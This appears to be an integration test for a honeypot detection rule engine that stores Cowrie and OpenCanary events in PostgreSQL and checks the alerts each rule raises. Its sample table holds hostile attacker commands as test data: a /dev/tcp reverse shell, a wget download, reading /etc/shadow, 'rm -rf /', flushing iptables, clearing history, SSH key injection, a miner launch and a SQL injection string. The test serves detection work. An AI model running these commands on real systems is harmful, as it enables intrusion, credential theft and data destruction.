import assert from 'node:assert/strict';
import { randomUUID } from 'node:crypto';
import { readFileSync } from 'node:fs';
import pg from 'pg';
import { AlertRepository } from './alerts.js';
import { processOneInTransaction } from './automatic.js';
import { createRuleRevision, currentRules, DetectionSettingsRepository } from './detection.js';
import { EventRepository } from './events.js';
import { RULES, type Rule } from './rules.js';

/** Raw text as each honeypot writes it, so normalization is checked too. */
type Sample = { type: 'cowrie' | 'opencanary'; event: Record<string, unknown> };
const ssh = (eventid: string, more: Record<string, unknown> = {}): Sample => ({
  type: 'cowrie',
  event: { eventid: `cowrie.${eventid}`, session: 's1', ...more },
});
const command = (input: string): Sample => ssh('command.input', { input, message: `CMD: ${input}` });
const canary = (logtype: number, logdata: Record<string, unknown> = {}): Sample => ({
  type: 'opencanary',
  event: { logtype, src_port: 1, dst_port: 1, logdata },
});
const login = (index: number): Sample =>
  ssh('login.failed', { username: `name${index}`, password: `unusual-${index}` });
const facts = ['uname -a', 'whoami', 'cat /proc/cpuinfo', 'id', 'free -m'];
/** The event that counts for the rule the n-th time. */
const SAMPLES: Record<string, (index: number) => Sample> = {
  repeated_failed_authentication: login,
  slow_password_guessing: login,
  many_user_names: login,
  many_passwords: login,
  login_after_failures: login,
  default_credentials: () => ssh('login.failed', { username: 'admin', password: 'admin' }),
  login_accepted: () => ssh('login.success', { username: 'root', password: 'x' }),
  file_stored: () => ssh('session.file_download', { url: 'x' }),
  connection_burst: () => ssh('session.connect'),
  ssh_scanner: () => ssh('client.version', { version: 'SSH-2.0-ZGrab' }),
  several_honeypots: (index) => (index % 2 ? canary(3000) : ssh('session.connect')),
  system_discovery: (index) => command(facts[index]!),
  repeated_web_logins: () => canary(3001, { USERNAME: 'a', PASSWORD: 'b' }),
  repeated_ftp_logins: () => canary(2000, { USERNAME: 'a', PASSWORD: 'b' }),
  web_request_burst: () => canary(3000),
  web_scanner: () => canary(3000, { USERAGENT: 'Nikto/2.5' }),
  injection_attempt: () => canary(3001, { USERNAME: "x' OR '1'='1", PASSWORD: 'b' }),
  download_command: () => command('wget http://192.0.2.1/a'),
  program_execution: () => command('chmod +x a'),
  reverse_shell: () => command('bash -i >& /dev/tcp/192.0.2.1/1 0>&1'),
  scheduled_persistence: () => command('crontab -'),
  ssh_key_added: () => command('echo x >> ~/.ssh/authorized_keys'),
  account_change: () => command('useradd a'),
  credential_access: () => command('cat /etc/shadow'),
  trace_removal: () => command('history -c'),
  protection_disabled: () => command('iptables -F'),
  crypto_mining: () => command('xmrig'),
  destructive_command: () => command('rm -rf /'),
  botnet_probe: () => command('/bin/busybox MIRAI'),
  attack_on_others: () => command('nmap 192.0.2.0/24'),
};

async function main(): Promise<void> {
  const client = new pg.Client({
    host: 'postgres',
    database: 'hia',
    user: 'hia_app',
    password: readFileSync('/run/postgres/app-password', 'utf8').trim(),
  });
  await client.connect();
  try {
    await client.query('BEGIN');
    const { NormalizingEventStore } = await import('../normalization/processor.js');
    // The store manages its own transactions, which here become part of the one that is rolled back.
    const nested = {
      query: (sql: unknown, values?: unknown[]) =>
        client.query(
          (sql === 'BEGIN'
            ? 'SAVEPOINT stored'
            : sql === 'COMMIT'
              ? 'RELEASE SAVEPOINT stored'
              : sql === 'ROLLBACK'
                ? 'ROLLBACK TO SAVEPOINT stored'
                : sql) as string,
          values,
        ),
      release: () => undefined,
    };
    const store = new NormalizingEventStore({ connect: async () => nested, query: nested.query } as never);
    const run = randomUUID().slice(0, 8),
      base = Date.now() - 6 * 3_600_000,
      honeypots = { cowrie: `rules-${run}-ssh`, opencanary: `rules-${run}-web` };
    const send = async ({ type, event }: Sample, address: string, second: number): Promise<string> => {
      const eventId = randomUUID(),
        at = new Date(base + second * 1000).toISOString();
      const raw =
        type === 'cowrie'
          ? { ...event, timestamp: at, src_ip: address }
          : { ...event, src_host: address, utc_time: `${at.slice(0, -1).replace('T', ' ')}000` };
      await store.insert({
        eventId,
        sourceId: honeypots[type],
        sourceType: type,
        receivedAt: new Date().toISOString(),
        version: 1,
        rawEvent: JSON.stringify(raw),
      } as never);
      for (
        let i = 0;
        i < 1000 &&
        (
          await client.query('SELECT analysis_pending AS waiting FROM hia.normalized_events WHERE raw_event_id=$1', [
            eventId,
          ])
        ).rows[0].waiting;
        i++
      )
        assert.equal(await processOneInTransaction(client), true);
      return eventId;
    };
    const raised = async (
      rule: Rule,
      address: string,
    ): Promise<Array<{ id: string; severity: string; ids: string[]; links: string[]; description: string }>> =>
      (
        await client.query(
          `SELECT alert_id::text AS id, severity, evidence_ids::text[] AS ids, description,
        (SELECT array_agg(raw_event_id::text ORDER BY position) FROM hia.detection_alert_evidence e WHERE e.alert_id = a.alert_id) AS links
      FROM hia.detection_alerts a WHERE rule_key=$1 AND source_ip=$2::inet AND source_id LIKE $3 ORDER BY observed_to, detected_at`,
          [rule.key, address, `rules-${run}-%`],
        )
      ).rows;
    const switchRule = async (rule: Rule, enabled: boolean): Promise<void> => {
      const current = (await currentRules(client)).find(({ key }) => key === rule.key)!;
      await createRuleRevision(
        client,
        { enabled, threshold: current.threshold, windowSeconds: current.windowSeconds },
        rule.key,
      );
    };

    assert.deepEqual(Object.keys(SAMPLES).sort(), RULES.map(({ key }) => key).sort());
    let shown = '';
    for (const [index, rule] of RULES.entries()) {
      const address = `198.51.100.${index + 1}`,
        sample = SAMPLES[rule.key]!,
        needed = rule.threshold.value,
        evidence: string[] = [];
      for (let n = 0; n < needed; n++) {
        if (rule.kind !== 'sequence')
          assert.equal((await raised(rule, address)).length, 0, `${rule.key} raised too early`);
        evidence.push(await send(sample(n), address, n * 0.1));
      }
      if (rule.kind === 'sequence') {
        assert.equal((await raised(rule, address)).length, 0);
        evidence.push(await send(ssh('login.success', { username: 'root', password: 'x' }), address, needed));
      }
      const [alert, ...more] = await raised(rule, address);
      assert.ok(alert && !more.length, `${rule.key} did not raise exactly one alert`);
      assert.deepEqual([alert.severity, alert.ids, alert.links], [rule.severity, evidence, evidence], rule.key);
      assert.ok(!/unusual|MIRAI|192\.0\.2|name\d/.test(alert.description), `${rule.key} describes captured text`);
      // More of the same soon after belongs to the same alert. After a quiet window it is a new one.
      const again =
        rule.kind === 'sequence' ? ssh('login.success', { username: 'root', password: 'x' }) : sample(needed - 1);
      await send(again, address, needed + 1);
      assert.equal((await raised(rule, address)).length, 1, `${rule.key} raised twice for one activity`);
      if (rule.kind === 'count' && needed === 1) {
        await send(again, address, needed + 2 + rule.windowSeconds);
        assert.equal((await raised(rule, address)).length, 2, `${rule.key} stayed silent after a quiet window`);
      }
      // Switched off, the same activity from another address raises nothing.
      await switchRule(rule, false);
      const other = `203.0.113.${index + 1}`;
      for (let n = 0; n < Math.min(needed, 5); n++) await send(sample(n), other, n * 0.1);
      if (rule.kind === 'sequence') await send(again, other, 10);
      assert.equal((await raised(rule, other)).length, 0, `${rule.key} raised while it was off`);
      await switchRule(rule, true);
      shown = alert.id;
    }
    // Repeating one value is not many values.
    const names = RULES.find(({ key }) => key === 'many_user_names')!;
    for (let n = 0; n < 15; n++)
      await send(ssh('login.failed', { username: 'root', password: `p${n}` }), '198.51.100.200', n);
    assert.equal((await raised(names, '198.51.100.200')).length, 0);
    // A login that comes long after the failures is no sequence.
    const sequence = RULES.find(({ kind }) => kind === 'sequence')!;
    for (let n = 0; n < 5; n++) await send(login(n), '198.51.100.201', n);
    await send(
      ssh('login.success', { username: 'root', password: 'x' }),
      '198.51.100.201',
      sequence.windowSeconds + 10,
    );
    assert.equal((await raised(sequence, '198.51.100.201')).length, 0);

    // The website reads an alert of any rule with its texts and its events.
    const alerts = new AlertRepository(client as never, new EventRepository(client as never)),
      found = (await alerts.find(shown))!,
      bursts = await alerts.bursts([shown]);
    assert.deepEqual(
      [found.rule.key, found.rule.category, found.evidence.length, bursts[shown]],
      [
        RULES.at(-1)!.key,
        RULES.at(-1)!.category,
        1,
        { count: 1, countIsMinimum: true, lastAt: found.observedTo, offsetsMs: [0] },
      ],
    );
    assert.ok(found.rule.explanation && found.rule.meaning && found.rule.title !== found.rule.key);
    assert.equal(
      (await alerts.byRule({ includeTestActivity: false, sourceIps: ['198.51.100.1'] })).find(
        ({ key }) => key === RULES[0]!.key,
      )?.count,
      1,
    );
    assert.equal((await new DetectionSettingsRepository(client as never).history(names.key, 10)).length >= 3, true);
    // No captured password or user name reached the state of the rules, only digests.
    const state = await client.query(
      'SELECT count(*) FILTER (WHERE value_sha256 IS NOT NULL)::int AS digests, max(length(value_sha256)) AS size FROM hia.analysis_events WHERE source_ip <<= $1::inet',
      ['198.51.100.0/24'],
    );
    assert.ok(state.rows[0].digests > 0 && state.rows[0].size === 32);
    console.log(
      `Rule engine PostgreSQL verification passed for ${RULES.length} rules; synthetic transaction rolled back.`,
    );
  } finally {
    await client.query('ROLLBACK');
    await client.end();
  }
}
main().catch((error: unknown) => {
  console.error(
    'Rule engine PostgreSQL verification failed.',
    error instanceof assert.AssertionError ? error.message : error,
  );
  process.exitCode = 1;
});
